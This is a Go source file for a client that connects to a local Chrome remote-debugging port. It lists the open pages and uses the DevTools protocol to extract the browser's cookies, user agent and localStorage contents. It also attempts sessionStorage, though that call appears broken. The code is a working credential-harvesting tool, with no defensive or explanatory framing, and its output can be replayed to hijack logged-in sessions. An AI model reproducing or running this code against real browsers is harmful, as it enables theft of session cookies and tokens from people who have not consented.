package client

import (
	"encoding/json"
	"fmt"
	"github.com/gorilla/websocket"
	"github.com/tidwall/gjson"
	"io/ioutil"
	"log"
	"net/http"
	"net/url"
	"nslookup/lib/common"
	"time"
)

// CheckDebug 默认检测9221端口
func CheckDebug(port string) (bool, []byte,string) {
	var useragent string = "未获取"
	// 创建 HTTP 客户端
	client := &http.Client{
		Timeout: 3 * time.Second, // 设置超时时间为3秒
	}
	// 创建 GET 请求
	req, err := http.NewRequest("GET", "http://127.0.0.1:"+port+"/json", nil)
	if err != nil {
		fmt.Println("Error creating request:", err)
		return false, nil,useragent
	}

	// 设置 User-Agent
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.0.0 Safari/537.36")

	// 发送请求
	resp, err := client.Do(req)
	if err != nil {
		fmt.Println("Error sending request:", err)
		return false, nil,useragent
	}
	defer resp.Body.Close()

	// 处理响应
	if resp.StatusCode != http.StatusOK {
		fmt.Println("Unexpected status code:", resp.Status)
		return false, nil,useragent
	}

	bodyBytes, err := ioutil.ReadAll(resp.Body)
	if err != nil {
		fmt.Println("Error reading response body:", err)
		return false, nil,useragent
	}

	bodyString := string(bodyBytes)
	debugInfoList, err := BuildJson(bodyString)
	if err != nil {
		fmt.Println("Error:", err)
		return false, nil,useragent
	}
	if len(debugInfoList) > 0 {
		useragent = GetWebsocketApi(debugInfoList[0].WebSocketUrl, 3)
	}
	// 将debugInfoList编码为JSON字符串
	jsonData, err := json.Marshal(debugInfoList)
	if err != nil {
		fmt.Println("Error:", err)
		return false, nil,useragent
	}

	// 在这里可以进一步处理响应的数据

	return true, jsonData,useragent
}
func BuildJson(body string) ([]common.DeBugInfo, error) {
	titles := gjson.Get(body, "#.title")
	urls := gjson.Get(body, "#.url")
	webs := gjson.Get(body, "#.webSocketDebuggerUrl")
	pagetypes := gjson.Get(body, "#.type")

	var debugInfoList []common.DeBugInfo

	for id, _ := range titles.Array() {
		if pagetypes.Array()[id].String()=="page"{
			info := common.DeBugInfo{
				Title:        titles.Array()[id].String(),
				Url:          urls.Array()[id].String(),
				WebSocketUrl: webs.Array()[id].String(),
			}
			debugInfoList = append(debugInfoList, info)
		}
		
	}

	return debugInfoList, nil
}

type JsonInfo struct {
	Id     int
	Result string
}

func sendMessage(conn *websocket.Conn, id int, method string, params map[string]interface{}) error {
	message := map[string]interface{}{
		"id":     id,
		"method": method,
		"params": params,
	}
	return conn.WriteJSON(message)
}
func receiveMessage(conn *websocket.Conn) (JsonInfo, error) {

	_, message, err := conn.ReadMessage()

	if err != nil {
		log.Println("读取消息错误:", err)
	}
	response := GetJsonInfo(string(message))
	//fmt.Println(response)
	return response, err
}
func GetJsonInfo(body string) JsonInfo {
	var x JsonInfo
	id := gjson.Get(body, "id")
	cookies := gjson.Get(body, "result")
	x.Id = int(id.Int())
	x.Result = cookies.String()
	return x
}
func GetWebsocketApi(websocketURL string, msgid int) string {
	//var webInfo WebInfo
	wsURL := websocketURL
	//fmt.Println("websocketURL:",websocketURL)
	// 解析 WebSocket URL
	u, err := url.Parse(wsURL)
	if err != nil {
		log.Fatal(err)
		return ""
	}

	// 创建 WebSocket 连接
	conn, _, err := websocket.DefaultDialer.Dial(u.String(), nil)
	if err != nil {
		log.Fatal(err)
		return ""
	}
	defer conn.Close()

	// 发送初始化消息，启用 Network 域
	if err := sendMessage(conn, 1, "Network.enable", nil); err != nil {
		log.Println("发送初始化消息错误:", err)
		return "发送初始化消息错误"
	}
	switch msgid {
	case 2:
		if err = sendMessage(conn, 2, "Network.getCookies", nil); err != nil {
			log.Println("发送获取 Cookies 命令错误:", err)
			return "获取 Cookies 命令错误!"
		}
	case 3:
		getuseragentParams := map[string]interface{}{
			"expression": "navigator.userAgent;",
		}
		// 发送获取用户代理命令
		if err := sendMessage(conn, 3, "Runtime.evaluate", getuseragentParams); err != nil {
			log.Println("发送获取用户ua命令错误:", err)
			return "获取用户ua命令错误!"
		}
	case 4:
		localStorageParams := map[string]interface{}{
			"expression": `var stm = "";
	for(var i=0 ; i< localStorage.length; i++)
		{ 
		 var key = localStorage.key(i);
		 var value = localStorage.getItem(key);
		stm = stm + "localStorage.setItem('"+ key + "','" +value +"');"
		}`,
		}
		if err := sendMessage(conn, 4, "Runtime.evaluate", localStorageParams); err != nil {
			log.Println("发送获取 Local Storage 数据命令错误:", err)
			return "获取 Local Storage 数据命令错误!"
		}
	case 5:
		sessionStorageParams := map[string]interface{}{
			"expression": `var stm = "";
for (var i = 0; i < sessionStorage.length; i++) {
  var key = sessionStorage.key(i);
  var value = sessionStorage.getItem(key);
  stm = stm + "sessionStorage.setItem('" + key + "','" + value + "');";
}`,
		}
		if err := sendMessage(conn, 5, "DOMStorage.getDOMStorageItems", sessionStorageParams); err != nil {
			log.Println("发送获取 Session Storage 数据命令错误:", err)
			return "获取 Session Storage 数据命令错误!"
		}
	}

	// 接收并处理响应
	for {
		response, err := receiveMessage(conn)
		if err != nil {
			log.Println("接收消息错误:", err)
			return "接收消息错误!"
		}
		switch response.Id {
		case 1:

		case 2:
			return response.Result
		case 3:
			return Get(response.Result)
		case 4:
			return Get(response.Result)
		case 5:
			return Get(response.Result)
		default:
			return "获取失败！"
		}
	}
}
func Get(body string) string {
	//fmt.Println("Body:", body)
	info := gjson.Get(body, "result.value")
	return info.String()
}
